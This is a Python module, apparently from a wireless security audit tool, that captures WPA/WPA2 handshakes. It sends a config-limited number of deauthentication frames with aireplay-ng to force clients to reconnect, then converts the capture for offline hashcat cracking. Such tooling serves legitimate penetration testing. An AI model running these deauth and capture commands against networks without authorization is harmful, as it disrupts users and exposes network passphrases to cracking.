"""Targeted WPA/WPA2 handshake capture.

Capture on the AP channel, send a bounded number of deauth frames to force a
reconnect, then convert the .cap into hashcat 22000 with hcxpcapngtool. The
deauth count and capture window are capped by config limits.
"""

from __future__ import annotations

import time
from pathlib import Path
from typing import List

from ..findings import Finding
from ..runner import Command, Result
from .base import Module, ModuleContext, TargetModule


class HandshakeModule(TargetModule):
    name = "handshake"
    description = "Capture a WPA/WPA2 handshake and convert it for hashcat"
    feature = "handshake"
    requires = ("airodump-ng", "aireplay-ng", "hcxpcapngtool")

    def plan(self, ctx: ModuleContext) -> List[Command]:
        target = ctx.target
        assert target is not None
        stamp = time.strftime("%Y%m%d-%H%M%S")
        prefix = ctx.path(f"hs-{target.bssid.replace(':', '')}-{stamp}")
        hashes = ctx.path(f"hs-{target.bssid.replace(':', '')}-{stamp}.22000")
        deauth = int(min(ctx.config.limit("deauth_count"), 64))
        channel = str(target.channel or "1")
        commands = [
            Command(
                [
                    "airodump-ng",
                    "-c",
                    channel,
                    "--bssid",
                    target.bssid,
                    "-w",
                    str(prefix),
                    ctx.config.interface,
                ],
                timeout=ctx.config.limit("capture_seconds"),
                note=f"targeted capture on channel {channel}",
            )
        ]
        if deauth > 0 and ctx.config.is_enabled("deauth"):
            commands.append(
                Command(
                    ["aireplay-ng", "--deauth", str(deauth), "-a", target.bssid, ctx.config.interface],
                    timeout=30,
                    note=f"send {deauth} deauth frames to force a reconnect",
                )
            )
        commands.append(
            Command(
                ["hcxpcapngtool", "-o", str(hashes), str(prefix) + "-01.cap"],
                timeout=120,
                note="convert capture to hashcat 22000",
            )
        )
        ctx.hash_path = hashes  # type: ignore[attr-defined]
        return commands

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run:
            return []
        hashes: Path = getattr(ctx, "hash_path")
        cap_files = sorted(ctx.output_dir.glob("hs-*.cap"))
        for cap in cap_files:
            ctx.register_capture("handshake-cap", cap)
        if not hashes.exists() or not hashes.read_text(encoding="utf-8", errors="replace").strip():
            return [
                Finding(
                    severity="low",
                    title="No handshake captured",
                    detail="No client reconnected during the window. Retry with more clients nearby or a longer capture.",
                    target=ctx.target.bssid if ctx.target else "",
                )
            ]
        ctx.register_capture("handshake-hashes", hashes)
        return [
            Finding(
                severity="critical",
                title="WPA handshake captured",
                detail=(
                    "A 4-way handshake was captured and converted for hashcat. "
                    "This proves the passphrase can be tested offline; use a long random PSK."
                ),
                target=ctx.target.bssid if ctx.target else "",
                evidence=str(hashes),
            )
        ]
